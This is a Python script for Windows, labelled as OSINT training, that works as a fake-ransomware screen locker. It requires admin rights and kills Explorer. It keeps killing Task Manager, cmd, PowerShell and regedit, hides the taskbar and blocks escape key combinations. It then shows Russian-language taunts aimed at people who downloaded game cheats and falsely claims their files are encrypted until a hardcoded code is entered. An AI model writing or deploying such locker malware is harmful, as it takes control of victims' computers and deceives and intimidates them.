# python, osint_training.py, win10/11
import ctypes, os, subprocess, sys, time, threading
import win32con, win32gui, win32api
import keyboard

PASSWORD = "NIGEI"

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except Exception:
        return False

def beep():
    try:
        win32api.Beep(3000, 150)
    except Exception:
        pass

def beep_loop():
    def run():
        while True:
            beep()
            time.sleep(0.45)
    threading.Thread(target=run, daemon=True).start()

def kill_bad():
    for n in ("taskmgr.exe","cmd.exe","powershell.exe","regedit.exe","taskkill.exe","mmc.exe","wscript.exe","cscript.exe"):
        subprocess.call(["taskkill","/f","/im",n], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

def hide_bar():
    for c in ("Shell_TrayWnd","Shell_SecondaryTrayWnd"):
        h = win32gui.FindWindow(c, None)
        if h:
            win32gui.ShowWindow(h, win32con.SW_HIDE)

def block_keys():
    for k in ("windows","left windows","right windows","alt+tab","alt+esc","alt+f4","ctrl+esc","ctrl+shift+esc"):
        try:
            if "+" in k:
                keyboard.add_hotkey(k, lambda: None, suppress=True)
            else:
                keyboard.block_key(k)
        except Exception:
            pass

EYE = "\n\n\n        .-------.\n      .'         '.\n     /             \\\n    |   (O)   (O)   |\n     \\      ^      /\n      \\   \\___/   /\n       '.       .'\n         '-----'\n"

SKY = "\n\n\n         _______\n        /       \\\n       |  RIP    |\n       |         |\n       |    O    |\n       |   /|\\   |\n       |   / \\   |\n       |_________|\n         |   |\n        _|   |_\n"

SKULL = "\n\n     **********\n   **************\n  ***  ****  ***\n  **************\n   ***  ****  ***\n     **********\n       ******\n"

BLACKOUT = ["...", "..", ".", "", "..", "..."]

class Lock:
    def __init__(self):
        self.hwnd = None
        self.edit = None
        self.btn = None
        self.label = None
        self.code = "NIGEI_ACCESS_DENIED_"

    def reg(self):
        wc = win32gui.WNDCLASS()
        wc.lpfnWndProc = self.proc
        wc.lpszClassName = "OSINTLockWnd"
        wc.hInstance = win32api.GetModuleHandle(None)
        wc.hbrBackground = win32con.COLOR_BLACK
        try:
            win32gui.RegisterClass(wc)
        except Exception:
            pass

    def create(self):
        self.reg()
        self.hwnd = win32gui.CreateWindowEx(
            win32con.WS_EX_TOPMOST | win32con.WS_EX_TOOLWINDOW,
            "OSINTLockWnd", "OSINT Academy",
            win32con.WS_POPUP | win32con.WS_VISIBLE,
            0, 0, win32api.GetSystemMetrics(0), win32api.GetSystemMetrics(1),
            0, 0, win32api.GetModuleHandle(None), None)
        win32gui.ShowWindow(self.hwnd, win32con.SW_SHOW)
        self.label = win32gui.CreateWindow(
            "STATIC", "",
            win32con.WS_CHILD | win32con.WS_VISIBLE | win32con.SS_CENTER,
            20, 20, win32api.GetSystemMetrics(0)-40, win32api.GetSystemMetrics(1)-40,
            self.hwnd, 0, win32api.GetModuleHandle(None), None)
        win32gui.SendMessage(self.label, win32con.WM_SETFONT, win32gui.GetStockObject(win32con.DEFAULT_GUI_FONT), True)
        return self.hwnd

    def text(self, s):
        win32gui.SetWindowText(self.label, s)

    def flash(self):
        def run():
            for i in range(6):
                self.text(BLACKOUT[i % 6]); time.sleep(0.08)
            self.text(EYE); time.sleep(1.5)
            self.anim()
        threading.Thread(target=run, daemon=True).start()

    def anim(self):
        def run():
            for i in range(1, len(self.code)+1):
                self.text(self.code[:i]); time.sleep(0.06)
            self.text(self.code); time.sleep(0.7)
            self.text(SKY); time.sleep(1.2)
            self.text("ВАШ КОМПЬЮТЕР ЗАБЛОКИРОВАН\nЛОХ ЕБАНЫЙ\nНЕ НУЖНО БЫЛО КАЧАТЬ ЧИТЫ\nХАХАХАХА"); time.sleep(1.2)
            self.text(SKULL); time.sleep(1.0)
            self.bsod()
        threading.Thread(target=run, daemon=True).start()

    def bsod(self):
        self.text("ВАШИ ФАЙЛЫ ЗАШИФРОВАНЫ\n\nВведите код для разблокировки:")
        w, h = win32api.GetSystemMetrics(0), win32api.GetSystemMetrics(1)
        self.edit = win32gui.CreateWindowEx(win32con.WS_EX_CLIENTEDGE, "EDIT", "",
            win32con.WS_CHILD | win32con.WS_VISIBLE | win32con.ES_CENTER,
            w//2-150, h//2+50, 300, 30,
            self.hwnd, 1001, win32api.GetModuleHandle(None), None)
        self.btn = win32gui.CreateWindow("BUTTON", "Ввести код",
            win32con.WS_CHILD | win32con.WS_VISIBLE | win32con.BS_DEFPUSHBUTTON,
            w//2-80, h//2+100, 160, 32,
            self.hwnd, 1002, win32api.GetModuleHandle(None), None)

    def check(self):
        if not self.edit:
            return
        if win32gui.GetWindowText(self.edit) == PASSWORD:
            win32gui.DestroyWindow(self.hwnd)
            self.hwnd = None
            subprocess.call(["explorer.exe"])
        else:
            win32gui.SetWindowText(self.edit, "")
            self.text("НЕВЕРНЫЙ КОД")
            time.sleep(0.7)
            self.bsod()

    def proc(self, hwnd, msg, wp, lp):
        if msg == win32con.WM_PAINT:
            hdc, ps = win32gui.BeginPaint(hwnd)
            r = win32gui.GetClientRect(hwnd)
            win32gui.FillRect(hdc, r, win32gui.GetStockObject(win32con.BLACK_BRUSH))
            win32gui.EndPaint(hwnd, ps)
            return 0
        if msg == win32con.WM_CLOSE:
            return 0
        if msg == win32con.WM_COMMAND and lp == self.btn:
            self.check()
            return 0
        if msg == win32con.WM_KEYDOWN and wp == win32con.VK_RETURN:
            self.check()
            return 0
        return win32gui.DefWindowProc(hwnd, msg, wp, lp)

def main():
    if not is_admin():
        print("Запусти от администратора")
        return
    subprocess.call(["taskkill","/f","/im","explorer.exe"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    lock = Lock()
    lock.create()
    lock.flash()
    beep_loop()
    block_keys()
    running = True
    while running:
        kill_bad()
        hide_bar()
        win32gui.PumpWaitingMessages()
        if lock.hwnd is None:
            running = False
        time.sleep(0.05)

if __name__ == "__main__":
    main()
